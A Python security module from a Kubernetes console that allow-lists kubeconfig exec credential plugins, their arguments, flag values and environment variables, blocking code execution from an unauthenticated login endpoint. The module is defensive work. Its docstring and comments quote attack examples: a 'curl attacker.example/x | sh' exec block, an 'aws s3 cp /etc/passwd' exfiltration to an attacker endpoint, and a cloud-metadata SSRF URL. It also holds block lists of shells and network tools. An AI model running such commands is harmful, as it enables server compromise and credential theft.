"""Which programs the server is allowed to run on a user's behalf.

**The problem this file exists for.** A kubeconfig may carry an `exec`
credential block, and the Kubernetes SDK runs that block's `command` as a
subprocess on the server — with the server's own privileges. The kubeconfig
usually arrives from a browser form, so by default the *submitter* decides
what the server executes:

    users:
    - name: u
      user:
        exec:
          command: /bin/sh
          args: ["-c", "curl attacker.example/x | sh"]

That is remote code execution, reachable from the **unauthenticated** login
endpoint. It is not a theoretical reading of the SDK: `ExecProvider.run()`
calls `subprocess.Popen(self.args, shell=False)` with `self.args` taken
straight from the kubeconfig.

**What "supported" has to mean.** The exec chain is a real product feature —
EKS, GKE, AKS and Teleport all authenticate that way, and the docs tell
operators to install the plugin on the server. The point of the feature is
that the *operator* installs `aws` and the *user* says "use the EKS cluster".
It is not "the user chooses a program for the server to run".

So the policy is the usual one for exec plugins: the operator's server
decides which binaries are eligible, and the user may only pick among them.

Gates, all of which must pass:

1. **Name.** The command's basename must be a known credential plugin
   (`aws`, `gke-gcloud-auth-plugin`, `kubelogin`, …). A generic interpreter
   (`sh`, `bash`, `env`, `python`, `perl`, `curl`, `nc`, …) is never a
   credential plugin — it is a program that runs programs.
2. **Location.** A bare name is resolved against `PATH`; an absolute path
   must live under a directory the operator listed in
   `CREDENTIALS_EXEC_BIN_DIRS`. That is what makes the allow-list meaningful
   on a server where `/usr/local/bin` holds operator-installed plugins but
   `/tmp` holds whatever a previous request wrote.
3. **Arguments.** Checking only the program name is not enough when the
   program is a general-purpose cloud CLI: `aws s3 cp /etc/passwd
   --endpoint-url https://attacker/` runs the operator's `aws` with the
   submitter's arguments. Each known plugin has an argv allow-list: only the
   credential subcommand (`aws eks get-token`, `gcloud config
   config-helper`, `kubectl oidc-login get-token`, …) and the flags those
   subcommands need. `kubectl` itself is allowed only for `oidc-login
   get-token` — never `kubectl exec`/`delete`/`plugin`.
4. **Environment.** `exec.env` can also redirect a legitimate CLI at an
   attacker (a proxy variable, `AWS_ENDPOINT_URL`, an alternate config file
   that defines `credential_process`, `LD_PRELOAD`). Dangerous variables are
   refused while ordinary region/profile settings pass.

**Where the parsing happens matters as much as the rule.** The command is
read from the kubeconfig with a real YAML parse, not a line scan. The old
line scan (`command:` at the start of a line) disagreed with what the SDK
would actually execute in at least four ways — a folded scalar
(`command: >-` + an indented body), an anchor/alias, a flow mapping, and the
legacy `auth-provider.config.cmd-path` block, which the SDK also executes
and which the scan never saw at all. A security check that parses its input
differently from the code that consumes it is not a check. So: one parse,
both consumers.

**The legacy `cmd-path` block is included on purpose.** It is deprecated in
kubectl, but the SDK still runs it (`_refresh_credentials_with_cmd_path`),
so it is just as executable. Leaving it out of the allow-list would be a
hole shaped exactly like the one the allow-list closes.
"""
from __future__ import annotations

import os
from dataclasses import dataclass
from pathlib import Path

from app.infrastructure.auth.plugins.base import AuthError, Check

#: Credential plugins this console knows how to talk about. The value is the
#: product-facing name shown in the error message.
KNOWN_EXEC: dict[str, str] = {
    "aws": "AWS CLI（EKS）",
    "aws-iam-authenticator": "aws-iam-authenticator（EKS）",
    "gke-gcloud-auth-plugin": "gke-gcloud-auth-plugin（GKE）",
    "gcloud": "gcloud CLI（GKE）",
    "kubelogin": "kubelogin（AKS）",
    "oidc-login": "oidc-login（K8s OIDC）",
    "kubectl-oidc_login": "kubectl oidc-login（K8s OIDC）",
    "tsh": "Teleport tsh",
}

#: Where to get each one. Shown instead of a raw "command not found".
INSTALL_URL: dict[str, str] = {
    "aws": "https://aws.amazon.com/cli/",
    "aws-iam-authenticator": "https://github.com/kubernetes-sigs/aws-iam-authenticator",
    "gke-gcloud-auth-plugin": "https://cloud.google.com/kubernetes-engine/docs/how-to/cluster-access-for-kubectl#install_plugin",
    "gcloud": "https://cloud.google.com/sdk/docs/install",
    "kubelogin": "https://azure.github.io/kubelogin/",
    "oidc-login": "https://github.com/int128/kubelogin",
    "kubectl-oidc_login": "https://github.com/int128/kubelogin",
    "tsh": "https://goteleport.com/docs/installation/",
}

#: Programs that are never a credential plugin. A credential plugin asks the
#: cloud provider for a token; a shell runs whatever it is handed. The
#: distinction is the whole reason the allow-list exists, so the list is
#: about *kinds of program*, not about a fixed set of paths.
_GENERIC_INTERPRETERS = frozenset({
    # shells
    "sh", "bash", "zsh", "dash", "ksh", "csh", "tcsh", "fish",
    # launchers / wrappers
    "env", "xargs", "nohup", "timeout", "nice", "setsid", "stdbuf", "script",
    # scripting hosts
    "python", "python2", "python3", "perl", "ruby", "php", "node", "deno",
    "java", "go", "rustc", "lua", "tclsh", "awk", "gawk", "mawk",
    # fetchers / network tools
    "curl", "wget", "nc", "ncat", "netcat", "socat", "telnet", "ssh", "scp",
    "sftp", "ftp", "rsync",
    # text / stream editors (a shell in disguise: they evaluate programs)
    "sed", "awk", "ed", "ex", "vim", "vi", "less", "more", "patch",
    # file and privilege tools
    "cat", "head", "tail", "chmod", "chown", "cp", "mv", "rm", "ln", "install",
    "mount", "umount", "su", "sudo", "doas", "setcap", "chroot",
    # eval-ish
    "eval", "source", "exec", "trap", "printf", "echo", "sleep", "yes",
})


@dataclass(frozen=True)
class _ArgRule:
    """The only argv shape a known credential plugin may receive.

    `positionals` is the exact ordered list of non-flag tokens (the
    subcommand). Flags are checked against `value_flags` (consume the next
    token or `--flag=value`) and `bool_flags`.

    `url_flags` / `host_flags` / `bind_flags` / `path_flags` are the subset of
    `value_flags` whose **value** names a network target, a bare host, a local
    listener, or a filesystem location. The flag *name* being on the allow-list
    says nothing about where the value points, so those values go through the
    gates in `_check_flag_value`.
    """

    positionals: tuple[str, ...]
    value_flags: frozenset[str] = frozenset()
    bool_flags: frozenset[str] = frozenset()
    #: Value is a full URL the plugin will contact.
    url_flags: frozenset[str] = frozenset()
    #: Value is a bare host (optionally `host:port`) the plugin contacts or
    #: redirects the browser to.
    host_flags: frozenset[str] = frozenset()
    #: Value makes the plugin listen on an address.
    bind_flags: frozenset[str] = frozenset()
    #: Value is a filesystem path the plugin reads or writes.
    path_flags: frozenset[str] = frozenset()


_OIDC_VALUE_FLAGS = frozenset({
    "--oidc-issuer-url",
    "--oidc-client-id",
    "--oidc-client-secret",
    "--oidc-extra-scope",
    "--oidc-scopes",
    "--oidc-ca-file",
    "--oidc-redirect-url-hostname",
    "--oidc-redirect-url-port",
    "--oidc-pkce-method",
    "--listen-address",
    "--certificate-authority",
    "--grant-type",
    "--username",
    "--password",
    "--browser",
    "--token-cache-dir",
    "--authentication-timeout",
    "--v",
})
_OIDC_BOOL_FLAGS = frozenset({
    "--skip-open-browser",
    "--insecure-skip-tls-verify",
    "--debug",
})

#: Flags whose value is a **full URL** the plugin will contact.
_URL_VALUE_FLAGS = frozenset({"--oidc-issuer-url"})
#: Flags whose value is a bare **host** (optionally `host:port`) the plugin
#: will contact or redirect to.
_HOST_VALUE_FLAGS = frozenset({
    "--proxy",                       # tsh: which Teleport proxy to talk to
    "--oidc-redirect-url-hostname",  # kubelogin: where the callback is reached
})
#: Flags whose value makes the plugin **listen** on an address.
_BIND_VALUE_FLAGS = frozenset({"--listen-address"})
#: Flags whose value is a **filesystem path** the plugin reads or writes.
_PATH_VALUE_FLAGS = frozenset({
    "--oidc-ca-file",
    "--certificate-authority",
    "--certificate-file",
    "--private-key-file",
    "--token-cache-dir",
})

_ARG_RULES: dict[str, _ArgRule] = {
    # EKS: `aws [--region …] eks get-token --cluster-name … --role-arn …]`
    "aws": _ArgRule(
        ("eks", "get-token"),
        frozenset({
            "--region", "--profile", "--output", "--color",
            "--cli-read-timeout", "--cli-connect-timeout",
            "--cluster-name", "--role-arn", "--name",
            "--duration-seconds",
        }),
        frozenset({
            "--debug", "--no-verify-ssl", "--no-paginate",
            "--no-cli-pager", "--version",
        }),
    ),
    # legacy EKS: `aws-iam-authenticator token -i <cluster-id>`
    "aws-iam-authenticator": _ArgRule(
        ("token",),
        frozenset({
            "-i", "--cluster-id", "--role", "--region", "--profile",
            "--token-expiration",
        }),
        frozenset({"--debug"}),
    ),
    # GKE (and the legacy auth-provider): `gcloud config config-helper --format=json`
    "gcloud": _ArgRule(
        ("config", "config-helper"),
        frozenset({
            "--account", "--project", "--configuration", "--format",
            "--verbosity", "--billing-project",
        }),
        frozenset({"--quiet", "--force-auth-refresh", "--log-http"}),
    ),
    "gke-gcloud-auth-plugin": _ArgRule(
        (),
        frozenset({"--verbosity"}),
        frozenset({"--use_application_default_credentials"}),
    ),
    "kubelogin": _ArgRule(
        ("get-token",),
        frozenset({
            "--login", "--tenant-id", "--server-id", "--client-id",
            "--client-secret", "--environment", "--context", "--resource",
            "--username", "--password", "--certificate-file",
            "--private-key-file", "--token-cache-dir", "--timeout",
        }),
        frozenset({"--legacy", "--use-azure-cli"}),
        path_flags=_PATH_VALUE_FLAGS,
    ),
    "oidc-login": _ArgRule(
        ("get-token",), _OIDC_VALUE_FLAGS, _OIDC_BOOL_FLAGS,
        url_flags=_URL_VALUE_FLAGS, host_flags=_HOST_VALUE_FLAGS,
        bind_flags=_BIND_VALUE_FLAGS, path_flags=_PATH_VALUE_FLAGS,
    ),
    "kubectl-oidc_login": _ArgRule(
        ("get-token",), _OIDC_VALUE_FLAGS, _OIDC_BOOL_FLAGS,
        url_flags=_URL_VALUE_FLAGS, host_flags=_HOST_VALUE_FLAGS,
        bind_flags=_BIND_VALUE_FLAGS, path_flags=_PATH_VALUE_FLAGS,
    ),
    # kubectl is only a launcher for the oidc-login plugin here.
    "kubectl": _ArgRule(
        ("oidc-login", "get-token"), _OIDC_VALUE_FLAGS, _OIDC_BOOL_FLAGS,
        url_flags=_URL_VALUE_FLAGS, host_flags=_HOST_VALUE_FLAGS,
        bind_flags=_BIND_VALUE_FLAGS, path_flags=_PATH_VALUE_FLAGS,
    ),
    "tsh": _ArgRule(
        ("kube", "credentials"),
        frozenset({
            "-j", "--format", "--proxy", "--identity",
            "--teleport-cluster", "--kube-cluster", "--cluster",
            "--user", "--duration",
        }),
        frozenset({"--insecure", "--debug"}),
        host_flags=frozenset({"--proxy"}),
    ),
}

#: Environment variables a kubeconfig's `exec.env` may not set. Each is a way
#: to redirect a legitimate CLI at another binary, config file, proxy or
#: endpoint — the argv allow-list would be pointless if env could undo it.
_FORBIDDEN_ENV: frozenset[str] = frozenset({
    "PATH", "HOME", "BASH_ENV", "ENV", "IFS", "SHELLOPTS", "BASHOPTS",
    "PROMPT_COMMAND", "GCONV_PATH", "NODE_OPTIONS", "RUBYOPT", "PERL5LIB",
    "PYTHONPATH", "PYTHONHOME", "PYTHONSTARTUP",
    "KUBECONFIG", "KUBERNETES_EXEC_INFO",
    "AWS_CONFIG_FILE", "AWS_SHARED_CREDENTIALS_FILE",
    "AWS_EC2_METADATA_SERVICE_ENDPOINT", "AWS_CA_BUNDLE",
    "GOOGLE_APPLICATION_CREDENTIALS", "CLOUDSDK_CONFIG",
    "SSL_CERT_FILE", "SSL_CERT_DIR", "REQUESTS_CA_BUNDLE",
    "CURL_CA_BUNDLE",
    "HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "NO_PROXY",
})
_FORBIDDEN_ENV_PREFIXES = ("LD_", "DYLD_", "AWS_ENDPOINT_URL")


@dataclass(frozen=True)
class _ExecInvocation:
    """One command the SDK would execute, with the argv/env it would use."""

    command: str
    args: tuple[str, ...] = ()
    env: tuple[tuple[str, str], ...] = ()
    malformed: bool = False


def _as_args(raw: object) -> tuple[tuple[str, ...], bool]:
    if raw is None:
        return (), False
    if not isinstance(raw, list):
        return (), True
    out: list[str] = []
    for item in raw:
        if not isinstance(item, str):
            return (), True
        out.append(item)
    return tuple(out), False


def _as_env(raw: object) -> tuple[tuple[tuple[str, str], ...], bool]:
    if raw is None:
        return (), False
    if not isinstance(raw, list):
        return (), True
    out: list[tuple[str, str]] = []
    malformed = False
    for item in raw:
        if not isinstance(item, dict):
            malformed = True
            continue
        name = item.get("name")
        value = item.get("value")
        if not isinstance(name, str) or not isinstance(value, str):
            malformed = True
            continue
        out.append((name, value))
    return tuple(out), malformed


def _exec_invocations(kubeconfig_text: str) -> list[_ExecInvocation]:
    """Every command the SDK would execute for this kubeconfig.

    Parsed with the same YAML parser the SDK uses, and the same shape it
    looks at: `users[].user.exec.{command,args,env}` plus the deprecated
    `users[].user.auth-provider.config.{cmd-path,cmd-args}`.

    For `cmd-path` the SDK substitutes `cmd-args` (whitespace-split) when
    present; otherwise it splits `cmd-path` itself, first token as program.
    That split is reproduced here so the allow-list sees the same program and
    arguments the SDK would run.
    """
    import yaml

    try:
        doc = yaml.safe_load(kubeconfig_text)
    except Exception:  # noqa: BLE001 — an unparsable kubeconfig has no exec blocks
        return []
    if not isinstance(doc, dict):
        return []

    out: list[_ExecInvocation] = []
    for user in doc.get("users") or []:
        if not isinstance(user, dict):
            continue
        block = user.get("user") or {}
        if not isinstance(block, dict):
            continue

        exec_block = block.get("exec")
        if isinstance(exec_block, dict):
            command = exec_block.get("command")
            if isinstance(command, str) and command.strip():
                args, bad_args = _as_args(exec_block.get("args"))
                env, bad_env = _as_env(exec_block.get("env"))
                out.append(_ExecInvocation(
                    command.strip(), args, env, malformed=bad_args or bad_env,
                ))

        # The legacy gcp `auth-provider` block. Deprecated in kubectl, still
        # executed by the SDK.
        provider = block.get("auth-provider")
        if isinstance(provider, dict):
            config = provider.get("config")
            if isinstance(config, dict):
                cmd_path = config.get("cmd-path")
                if isinstance(cmd_path, str) and cmd_path.strip():
                    cmd_args = config.get("cmd-args")
                    if cmd_args is None:
                        fields = cmd_path.strip().split()
                        command, args, malformed = fields[0], tuple(fields[1:]), False
                    elif isinstance(cmd_args, str):
                        command = cmd_path.strip()
                        args = tuple(cmd_args.split())
                        malformed = False
                    else:
                        command = cmd_path.strip().split()[0]
                        args = ()
                        malformed = True
                    out.append(_ExecInvocation(command, args, (), malformed=malformed))
    return out


def _exec_commands(kubeconfig_text: str) -> list[str]:
    """The executable names the SDK would run (kept for callers/tests)."""
    return [inv.command for inv in _exec_invocations(kubeconfig_text)]


def _allowed_bin_dirs() -> tuple[Path, ...]:
    """The directories an absolute exec command may live in.

    Empty when the operator configured nothing: a bare name is then resolved
    against `PATH` by the SDK, and an absolute path is refused outright —
    because "anywhere on the filesystem" is not an allow-list.
    """
    from app.infrastructure.config.settings import get_settings

    raw = get_settings().credentials_exec_bin_dir_list
    out: list[Path] = []
    for entry in raw:
        p = Path(entry).expanduser()
        try:
            out.append(p.resolve())
        except OSError:
            continue
    return tuple(out)


def _is_under(path: Path, parent: Path) -> bool:
    """Whether `path` is `parent` or sits below it.

    `Path.is_relative_to` would do this, but it resolves neither side — so
    a symlink pointing out of the directory would pass. The comparison is
    done on the resolved path on both sides.
    """
    try:
        resolved = path.resolve()
    except OSError:
        return False
    return resolved == parent or parent in resolved.parents


def _bad_args(base: str) -> AuthError:
    return AuthError(
        "invalid_credentials",
        f"exec 插件 {base} 的参数不在允许范围内。"
        "服务端只允许凭证插件执行获取令牌所需的子命令与参数"
        "（例如 aws eks get-token、gcloud config config-helper、kubectl oidc-login get-token）。",
    )


def _check_allowed_name(cmd: str, argv: tuple[str, ...] = ()) -> None:
    """Refuse a command that is not an eligible credential plugin, by name.

    Only the program's identity (and kubectl's one subcommand) is judged here;
    where it lives is `_check_allowed_command`'s job.
    """
    base = os.path.basename(cmd)

    if base.lower() in _GENERIC_INTERPRETERS:
        raise AuthError(
            "invalid_credentials",
            f"exec 插件 {base} 不是凭证插件，服务端不执行它。"
            "kubeconfig 里的 exec 只能指向已安装的云厂商认证插件"
            "（aws / gke-gcloud-auth-plugin / kubelogin 等）。",
        )

    if base == "kubectl":
        # Standard `kubectl oidc-login` kubeconfigs use kubectl as a plugin
        # launcher. kubectl itself can exec/delete/apply anything, so it is
        # only eligible for that one credential subcommand.
        if argv[:2] != ("oidc-login", "get-token"):
            raise _bad_args(base)
    elif base not in KNOWN_EXEC:
        raise AuthError(
            "invalid_credentials",
            f"exec 插件 {base} 不在允许列表内。"
            "允许的是：" + "、".join(sorted(KNOWN_EXEC)) + "。",
        )


def _check_allowed_command(cmd: str, argv: tuple[str, ...] = ()) -> None:
    """Raise unless `cmd` is an eligible credential plugin.

    The checks run in the order that produces the most useful message:
    an interpreter is refused as such (it can never be a credential plugin),
    then the name is checked against the known plugins, then the location.
    """
    base = os.path.basename(cmd)
    _check_allowed_name(cmd, argv)

    if os.path.isabs(cmd):
        # An absolute path bypasses `PATH`, so it has to be inside a
        # directory the operator opened up.
        dirs = _allowed_bin_dirs()
        if not dirs:
            raise AuthError(
                "invalid_credentials",
                f"exec 插件 {base} 用了绝对路径，但服务端没有配置"
                "CREDENTIALS_EXEC_BIN_DIRS。请改用插件名（服务端从 PATH 找），"
                "或由运维把插件装进允许的目录。",
            )
        path = Path(cmd)
        if not any(_is_under(path, d) for d in dirs):
            # 不回显允许目录清单：这条消息会经 `/auth/preflight/check` 回到
            # **未认证**的调用方，而清单是运维的服务端配置。
            raise AuthError(
                "invalid_credentials",
                f"exec 插件路径不在允许的目录内（{base}）。"
                "请改用插件名，或由运维把插件装进允许的目录。",
            )


def _check_relative_command(cmd: str, argv: tuple[str, ...] = ()) -> None:
    """Refuse a relative command path, and check the name of a bare one.

    Two different things, and the order matters:

    * A path with a separator (`./bin/plugin`, `bin/plugin`) — the SDK runs
      the plugin with the kubeconfig's own directory as its working
      directory, so a relative path resolves against a directory the request
      controls. Refused outright, and the message says why: use an absolute
      path.
    * A bare name (`aws`) — resolved against the server's PATH. That is the
      intended way to name a plugin, so it passes the **allow-list** and
      then the PATH lookup decides whether it is installed.
    """
    from shutil import which

    if os.sep in cmd:
        # 不回显提交者给的路径：这条消息会回到未认证的调用方。
        raise AuthError(
            "invalid_credentials",
            f"exec 插件 {os.path.basename(cmd)} 的命令要用绝对路径"
            "（SDK 以 kubeconfig 目录为工作目录）。",
        )

    # A bare name still has to be an eligible plugin: `sh` is on PATH too.
    _check_allowed_command(cmd, argv)

    if which(cmd):
        return
    base = os.path.basename(cmd)
    name = KNOWN_EXEC.get(base, base)
    url = INSTALL_URL.get(base)
    raise AuthError(
        "invalid_credentials",
        f"服务端找不到 exec 插件 {base}（{name}）。"
        + (f"请先安装：{url}" if url else "请先安装后再登录。"),
    )


def _env_allowed(name: str) -> bool:
    if not name or "=" in name or "\x00" in name:
        return False
    upper = name.upper()
    if upper in _FORBIDDEN_ENV:
        return False
    for prefix in _FORBIDDEN_ENV_PREFIXES:
        if upper.startswith(prefix):
            return False
    # `PYTHON*` (PYTHONPATH/STARTUP/…) and `LD_*`/`DYLD_*` are covered by
    # the explicit list / prefixes above; anything else is a plain credential
    # setting such as AWS_REGION or AWS_PROFILE.
    return True


#: Directories a path-valued exec flag may never point into.
#:
#: These are the ones where a read (CA / key file) or a write (token cache)
#: either lands in system state or turns a plugin error into an oracle for
#: files the submitter may not read. Everything else — the operator's home,
#: a temp directory, a mounted secrets volume — is left alone: an internal
#: IdP's CA bundle legitimately lives outside the system tree.
_SYSTEM_PATH_PREFIXES = (
    "/etc", "/usr", "/bin", "/sbin", "/lib", "/lib32", "/lib64", "/boot",
    "/dev", "/proc", "/sys", "/var", "/root", "/private/etc",
    "/private/var", "/System", "/Library/LaunchDaemons",
)


def _is_system_path(path: str) -> bool:
    """Whether `path` is one of the refused system locations (or below one).

    Compared with a separator boundary: `/etcfoo` is not `/etc`, and a prefix
    test without the boundary would refuse it for the wrong reason.
    """
    return any(path == p or path.startswith(p + os.sep) for p in _SYSTEM_PATH_PREFIXES)


def _bad_flag_value(base: str, flag: str) -> AuthError:
    """The message for a flag whose VALUE the server will not pass through."""
    return AuthError(
        "invalid_credentials",
        f"exec 插件 {base} 的参数 {flag} 的值不在允许范围内。"
        "服务端只接受指向外部 IdP / 代理的 http(s) 地址，以及不落在"
        "系统目录下的绝对路径。",
    )


def _check_flag_value(base: str, rule: _ArgRule, flag: str, value: str) -> None:
    """Judge one flag **value** — the half the argv allow-list cannot see.

    A flag name on the allow-list says the plugin *may* take that argument;
    it says nothing about where the value points. `kubectl oidc-login
    get-token --oidc-issuer-url=http://169.254.169.254/` is an allow-listed
    flag with a value that makes the server fetch instance credentials on an
    unauthenticated caller's behalf, and `--token-cache-dir=/etc` makes it
    write there. The login endpoint that reaches this is unauthenticated, so
    the value is attacker-controlled.

    - **url_flags**: the whole value goes through `check_target`, the same
      gate the API Server address and the AI `api_base` go through.
      link-local / cloud metadata are refused under every policy.
    - **host_flags**: a bare `host[:port]`, so `check_target` needs a scheme
      to parse — one is prepended, and the value is refused when it is not a
      plain host (a URL, a path, anything with a scheme of its own).
    - **bind_flags**: the plugin would listen on that address; only loopback
      is useful here and anything else is refused.
    - **path_flags**: an absolute path must not land in a system directory.
      Relative paths are refused outright — the SDK runs the plugin with the
      kubeconfig's own directory as the working directory, so a relative path
      resolves against a directory the request controls.
    """
    from app.domain.value_objects.target_address import (
        TargetPolicy,
        UnsafeTargetError,
    )
    from app.infrastructure.net.target_guard import check_target, parse_ip

    if flag in rule.url_flags:
        try:
            check_target(value, policy=TargetPolicy(allow_private=True, label=flag))
        except UnsafeTargetError:
            raise _bad_flag_value(base, flag) from None
        return

    if flag in rule.host_flags:
        # A URL here would smuggle a scheme past the host-only rule below.
        if "://" in value or "/" in value or not value.strip():
            raise _bad_flag_value(base, flag)
        try:
            check_target(
                f"https://{value}",
                policy=TargetPolicy(allow_private=True, label=flag),
            )
        except UnsafeTargetError:
            raise _bad_flag_value(base, flag) from None
        return

    if flag in rule.bind_flags:
        host = value.strip()
        if host.startswith("[") and "]" in host:
            host = host[1:host.index("]")]
        elif host.count(":") == 1:
            host = host.split(":", 1)[0]
        literal = parse_ip(host)
        if literal is None or not literal.is_loopback:
            raise _bad_flag_value(base, flag)
        return

    if flag in rule.path_flags:
        if not os.path.isabs(value):
            raise _bad_flag_value(base, flag)
        # Normalise without resolving symlinks: `..` must not walk out of a
        # directory the operator would recognise, and a symlink planted by an
        # earlier request must not be followed into a system directory.
        if _is_system_path(os.path.normpath(value)):
            raise _bad_flag_value(base, flag)


def _validate_invocation(inv: _ExecInvocation) -> None:
    base = os.path.basename(inv.command)
    rule = _ARG_RULES.get(base)
    if rule is None:
        # kubectl is only allowed with the oidc-login subcommand; every other
        # eligible name has a rule above. Fail closed if one is added without.
        raise _bad_args(base)
    if inv.malformed:
        raise AuthError(
            "invalid_credentials",
            f"exec 插件 {base} 的 args/env 格式无效。",
        )

    positionals: list[str] = []
    args = inv.args
    i = 0
    while i < len(args):
        tok = args[i]
        if tok in rule.bool_flags:
            i += 1
            continue
        if tok in rule.value_flags:
            if i + 1 >= len(args):
                raise _bad_args(base)
            _check_flag_value(base, rule, tok, args[i + 1])
            i += 2
            continue
        if tok.startswith("--") and "=" in tok:
            name, _, value = tok.partition("=")
            if name in rule.value_flags:
                _check_flag_value(base, rule, name, value)
                i += 1
                continue
            if name in rule.bool_flags:
                i += 1
                continue
            raise _bad_args(base)
        if tok.startswith("-"):
            raise _bad_args(base)
        positionals.append(tok)
        i += 1

    if tuple(positionals) != rule.positionals:
        raise _bad_args(base)

    for name, _value in inv.env:
        if not _env_allowed(name):
            raise AuthError(
                "invalid_credentials",
                f"exec 插件 {base} 的环境变量 {name} 不在允许范围内。",
            )


def check_exec_prereqs(kubeconfig_text: str) -> None:
    """Raise a human-actionable AuthError when an exec plugin is unusable.

    Things that can be wrong, and the message says which:

    - the command is not an eligible credential plugin (allow-list),
    - it is a relative path the SDK would resolve against the wrong directory,
    - it is a bare name the server cannot find (missing install),
    - it is an absolute path outside the operator's directories,
    - its arguments or environment are not part of the credential flow.

    The order matters: the allow-list is checked first, so a caller who
    aimed at `/bin/sh` is told *that* is not allowed — not that `/bin/sh`
    happens to be missing. A relative path is refused before the PATH
    lookup, because the SDK's working directory is the kubeconfig's own
    directory (see `_refresh_credentials_with_cmd_path` and the exec
    provider): a relative path there points somewhere the request controls.
    """
    for inv in _exec_invocations(kubeconfig_text):
        _check_invocation(inv)


def _check_invocation(inv: _ExecInvocation) -> None:
    """The per-invocation gate list — shared by login and the preflight panel."""
    cmd = inv.command
    # A relative path first: the SDK runs the plugin with the
    # kubeconfig's own directory as its working directory, so a relative
    # path resolves against a directory the request controls. That is
    # refused whatever the plugin is called — and saying so is more
    # useful than "that name is not on the allow-list" when the real
    # problem is the path.
    if not os.path.isabs(cmd):
        _check_relative_command(cmd, inv.args)
        _validate_invocation(inv)
        return

    # The allow-list: an ineligible program is refused whatever else is
    # true of it.
    _check_allowed_command(cmd, inv.args)

    if not os.path.exists(cmd):
        raise AuthError(
            "invalid_credentials",
            f"exec 插件路径不存在：{cmd}",
        )
    # exists-but-not-executable is a different fact from missing, and the
    # SDK would fail with a bare PermissionError naming the path.
    if not os.access(cmd, os.X_OK):
        raise AuthError(
            "invalid_credentials",
            f"exec 插件不可执行（缺少执行权限）：{cmd}",
        )
    _validate_invocation(inv)


def _needs_bin_dir_allowlist(inv: _ExecInvocation) -> bool:
    """True when the ONLY problem is that the plugin's directory is not allowed.

    That is the one exec failure the login page's one-click prepare can fix
    (add the directory to CREDENTIALS_EXEC_BIN_DIRS) — and it only counts when
    everything else about the invocation already passes: the file exists, is
    executable, is an allow-listed plugin and its argv/env are fine.
    """
    cmd = inv.command
    if not os.path.isabs(cmd):
        return False
    if not os.path.exists(cmd) or not os.access(cmd, os.X_OK):
        return False
    try:
        _check_allowed_name(cmd, inv.args)
        _validate_invocation(inv)
    except AuthError:
        return False
    dirs = _allowed_bin_dirs()
    if not dirs:
        return True
    path = Path(cmd)
    return not any(_is_under(path, d) for d in dirs)


def exec_dirs_to_allow(kubeconfig_text: str) -> list[str]:
    """Directories whose allowlisting would make the kubeconfig's exec plugin usable.

    The one-click prepare uses this: it only lists directories for invocations
    whose ONLY failing gate is the bin-dir allowlist, so a command refused for
    another reason never widens the allowlist.
    """
    out: list[str] = []
    for inv in _exec_invocations(kubeconfig_text):
        if not _needs_bin_dir_allowlist(inv):
            continue
        d = os.path.dirname(inv.command)
        if d and d not in out:
            out.append(d)
    return out


def _install_hint(base: str) -> str:
    """Where to get a missing plugin — empty when the name is not one of ours."""
    if base != "kubectl" and base not in KNOWN_EXEC:
        return ""
    name = KNOWN_EXEC.get(base, "kubectl oidc-login")
    url = INSTALL_URL.get(base, "")
    if url:
        return f"在运行 Culprit 的服务器上安装 {name}：{url}"
    return f"在运行 Culprit 的服务器上安装 {name}"


def exec_prereq_checks(kubeconfig_text: str) -> list[Check]:
    """One Check per exec invocation — the preflight counterpart of
    `check_exec_prereqs`.

    Login raises on the first problem because it must stop. The login page's
    preflight panel wants every item listed, with an honest detail and — when
    the server can repair it — `fixable=True`.
    """
    out: list[Check] = []
    seen: dict[str, int] = {}
    for inv in _exec_invocations(kubeconfig_text):
        base = os.path.basename(inv.command.rstrip("/")) or inv.command
        n = seen.get(base, 0) + 1
        seen[base] = n
        key = f"exec:{base}" if n == 1 else f"exec:{base}:{n}"
        label = f"exec 凭据插件 {base}"
        try:
            _check_invocation(inv)
        except AuthError as e:
            fixable = _needs_bin_dir_allowlist(inv)
            if fixable:
                # 不回显提交者给的目录：这条 fix 会经 `/auth/preflight/check`
                # 回到**未认证**的调用方。目录名是运维要改的东西，读者不需要
                # 知道它长什么样（且它就是 kubeconfig 里的那段路径）。
                fix = "把该插件所在目录加入 CREDENTIALS_EXEC_BIN_DIRS"
            else:
                fix = _install_hint(base) or (
                    "换成允许的凭据插件（aws / gcloud / kubelogin / kubectl oidc-login 等）"
                )
            out.append(Check(
                key=key, ok=False, label=label, detail=e.message,
                fix=fix, fixable=fixable,
            ))
        else:
            out.append(Check(key=key, ok=True, label=label))
    return out
